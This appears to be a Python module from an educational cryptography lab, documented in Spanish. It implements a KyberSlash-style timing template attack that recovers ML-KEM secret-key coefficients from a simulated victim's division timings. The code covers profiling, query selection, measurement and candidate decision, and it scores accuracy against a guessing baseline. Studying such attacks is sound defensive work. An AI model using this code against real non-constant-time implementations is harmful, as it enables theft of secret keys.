"""Recuperación de la clave secreta a partir del tiempo (ataque de plantillas con ciphertexts elegidos).

Escenario simplificado (ver victima.c): el atacante manda ciphertexts con u = c
(constante) y un v que él elige, y cronometra a la víctima. Para cada
coeficiente i:     w_i = v_i − c·s_i (mod q),  y la víctima calcula Compress_d(w_i).

Paso 1 · PERFIL (en el dispositivo del atacante, con SU propia clave s = 0):
   cronometramos la víctima para cada valor de w. Cada medida trae ruido, así
   que agrupamos los w por el TAMAÑO (número de bits) del dividendo de
   Compress_d: es la hipótesis de KyberSlash ("la división tarda según el tamaño
   del dividendo"). Con cientos de w por grupo, la plantilla sale muy precisa.
Paso 2 · ELEGIR CONSULTAS: valores de v (y un c) para los que cada candidato
   s_i ∈ {−η..η} predice un patrón de tiempos DIFERENTE.
Paso 3 · MEDIR en la víctima esas consultas, muchas veces y mezcladas al azar.
Paso 4 · DECIDIR: el candidato cuyo patrón predicho se parece más al medido
   (restando la media: lo que no depende de s_i solo añade un desplazamiento).

Dos modos de cronometrar a la víctima:
  - "reducido": un coeficiente por llamada (victima.medir_uno). Es lo que verías
    en una CPU "en orden", donde la latencia de cada división se suma sin más.
  - "completo": la víctima procesa los 256 coeficientes por llamada. En los núcleos
    "fuera de orden" de este portátil las divisiones vecinas se solapan y la
    huella de UN coeficiente se mezcla con las demás: lo intentamos y lo contamos.

Si la víctima es constant-time, la plantilla es plana: ningún candidato predice
nada distinto y el atacante solo puede adivinar.

Ojo: el rechazo implícito de ML-KEM (Fase 3) NO protege de esto: la fuga ocurre
al calcular, antes de volver a cifrar y comparar.
"""

from __future__ import annotations

import time

import numpy as np

from cryptoserac.sidechannel.victima import N, Q, Victima, dividendo


def _medianas_por_entrada(ciclos: np.ndarray, indices: np.ndarray, n_entradas: int) -> np.ndarray:
    orden = np.argsort(indices, kind="stable")
    por = ciclos[orden].reshape(n_entradas, -1)  # cada entrada se midió el mismo número de veces
    return np.median(por, axis=1)


def bits_dividendo(variante: int) -> np.ndarray:
    """Número de bits del dividendo de Compress_d para cada w = 0..q−1."""
    return np.array([int(x).bit_length() for x in dividendo(np.arange(Q), variante)])


def perfil(victima: Victima, variante: int, reps: int = 60, semilla: int = 0, modo: str = "reducido") -> np.ndarray:
    """P[w] para w = 0..q−1 (mediana de `reps` medidas). Usa la clave del atacante: s = 0."""
    victima.fijar_secreto(np.zeros(N, dtype=np.int16))
    rnd = np.random.default_rng(semilla)
    cs = np.zeros(Q, dtype=np.uint16)
    indices = rnd.permutation(np.repeat(np.arange(Q, dtype=np.uint32), reps))
    if modo == "reducido":
        ciclos = victima.medir_uno(variante, 0, cs, np.arange(Q, dtype=np.uint16), indices)
    else:
        vs = np.zeros((Q, N), dtype=np.uint16)
        vs[:, 0] = np.arange(Q)                 # w_0 = v_0 (porque s = 0); el resto, w = 0
        ciclos = victima.medir(variante, cs, vs, indices)
    return _medianas_por_entrada(ciclos, indices, Q)


def plantilla(P: np.ndarray, variante: int) -> np.ndarray:
    """Plantilla por tamaño del dividendo: cada w recibe la mediana de su grupo de bits."""
    bits = bits_dividendo(variante)
    Pm = np.empty(Q)
    for k in np.unique(bits):
        Pm[bits == k] = np.median(P[bits == k])
    return Pm


def _patrones(P: np.ndarray, c: int, consultas: np.ndarray, candidatos: np.ndarray) -> np.ndarray:
    """Tiempo predicho para cada candidato (filas) y consulta (columnas), centrado por fila."""
    w = (consultas[None, :] - c * candidatos[:, None]) % Q
    pat = P[w]
    return pat - pat.mean(axis=1, keepdims=True)


def elegir_consultas(P: np.ndarray, eta: int = 2, n_consultas: int = 6,
                     cs: tuple[int, ...] = (1, 64, 331, 701, 1201)) -> tuple[int, np.ndarray, float]:
    """Elige c y n_consultas valores de v que mejor separan a los candidatos (búsqueda voraz).

    Puntuación de un conjunto de consultas: la distancia entre los dos
    candidatos MÁS parecidos (si esos dos se distinguen, todos se distinguen).
    """
    candidatos = np.arange(-eta, eta + 1)
    pares = [(a, b) for a in range(len(candidatos)) for b in range(a + 1, len(candidatos))]
    mejor = (0, np.array([], dtype=int), -1.0)
    todos_v = np.arange(Q)
    for c in cs:
        Pv = P[(todos_v[:, None] - c * candidatos[None, :]) % Q]   # (q, candidatos)
        elegidas: list[int] = []
        for _ in range(n_consultas):
            mejor_v, mejor_p = None, -1.0
            base = Pv[elegidas] if elegidas else np.zeros((0, len(candidatos)))
            for v in range(0, Q, 3):   # paso 3: suficiente y 3 veces más rápido
                if v in elegidas:
                    continue
                M = np.vstack([base, Pv[v]])
                M = M - M.mean(axis=0, keepdims=True)
                d = min(float(((M[:, a] - M[:, b]) ** 2).sum()) for a, b in pares)
                if d > mejor_p:
                    mejor_v, mejor_p = v, d
            elegidas.append(mejor_v)
        if mejor_p > mejor[2]:
            mejor = (c, np.array(elegidas), mejor_p)
    return mejor


def _decidir(med: np.ndarray, P: np.ndarray, c: int, consultas: np.ndarray, eta: int):
    candidatos = np.arange(-eta, eta + 1)
    pred = _patrones(P, c, np.asarray(consultas), candidatos)          # (candidatos, m)
    obs = med - med.mean(axis=1, keepdims=True)                         # (coef, m)
    errores = ((obs[:, None, :] - pred[None, :, :]) ** 2).sum(axis=2)   # (coef, candidatos)
    orden = np.sort(errores, axis=1)
    return candidatos[errores.argmin(axis=1)], (orden[:, 1] - orden[:, 0]) / (orden[:, 1] + 1e-9)


def atacar(victima: Victima, variante: int, P: np.ndarray, c: int, consultas: np.ndarray, eta: int = 2,
           reps: int = 200, semilla: int = 3, coeficientes: np.ndarray | None = None,
           modo: str = "reducido") -> dict:
    """Recupera s_i para cada coeficiente pedido (por defecto, los 256)."""
    rnd = np.random.default_rng(semilla)
    coef = np.arange(N) if coeficientes is None else np.asarray(coeficientes)
    m = len(consultas)
    t0 = time.perf_counter()
    if modo == "reducido":
        cs = np.full(m, c, dtype=np.uint16)
        vs = np.asarray(consultas, dtype=np.uint16)
        med = np.empty((len(coef), m))
        for k, i in enumerate(coef):
            indices = rnd.permutation(np.repeat(np.arange(m, dtype=np.uint32), reps))
            med[k] = _medianas_por_entrada(victima.medir_uno(variante, int(i), cs, vs, indices), indices, m)
        medidas = len(coef) * m * reps
    else:
        n_ent = len(coef) * m
        cs = np.full(n_ent, c, dtype=np.uint16)
        vs = np.zeros((n_ent, N), dtype=np.uint16)
        for k, i in enumerate(coef):
            vs[k * m:(k + 1) * m, i] = consultas
        indices = rnd.permutation(np.repeat(np.arange(n_ent, dtype=np.uint32), reps))
        med = _medianas_por_entrada(victima.medir(variante, cs, vs, indices), indices, n_ent).reshape(len(coef), m)
        medidas = len(indices)
    estimado, confianza = _decidir(med, P, c, consultas, eta)
    return {"coeficientes": coef, "estimado": estimado, "confianza": confianza, "medidas": int(medidas),
            "segundos_medida": time.perf_counter() - t0, "c": int(c), "consultas": list(map(int, consultas))}


def experimento(victima: Victima, variante: int, secreto: np.ndarray, eta: int = 2, reps_perfil: int = 60,
                reps_ataque: int = 200, semilla: int = 0, modo: str = "reducido",
                coeficientes: np.ndarray | None = None) -> dict:
    """Perfil (clave del atacante) -> consultas -> ataque contra la víctima (clave secreta) -> aciertos."""
    t0 = time.perf_counter()
    P = perfil(victima, variante, reps_perfil, semilla, modo)
    Pm = plantilla(P, variante)
    t_perfil = time.perf_counter() - t0
    c, consultas, separacion = elegir_consultas(Pm, eta)
    victima.fijar_secreto(secreto)                    # a partir de aquí, la víctima "de verdad"
    t1 = time.perf_counter()
    r = atacar(victima, variante, Pm, c, consultas, eta, reps_ataque, semilla + 1, coeficientes, modo)
    t_ataque = time.perf_counter() - t1
    aciertos = r["estimado"] == secreto[r["coeficientes"]]
    azar = float(np.mean(secreto == 0))  # quien dice siempre "0" (lo más probable con η = 2) acierta esto
    return {**r, "variante": variante, "modo": modo, "perfil": P, "plantilla": Pm, "separacion": separacion,
            "t_perfil": t_perfil, "t_ataque": t_ataque, "aciertos": int(aciertos.sum()),
            "total": int(len(aciertos)), "acierto_por_coef": aciertos, "referencia_azar": azar,
            "secreto": secreto, "medidas_perfil": Q * reps_perfil}
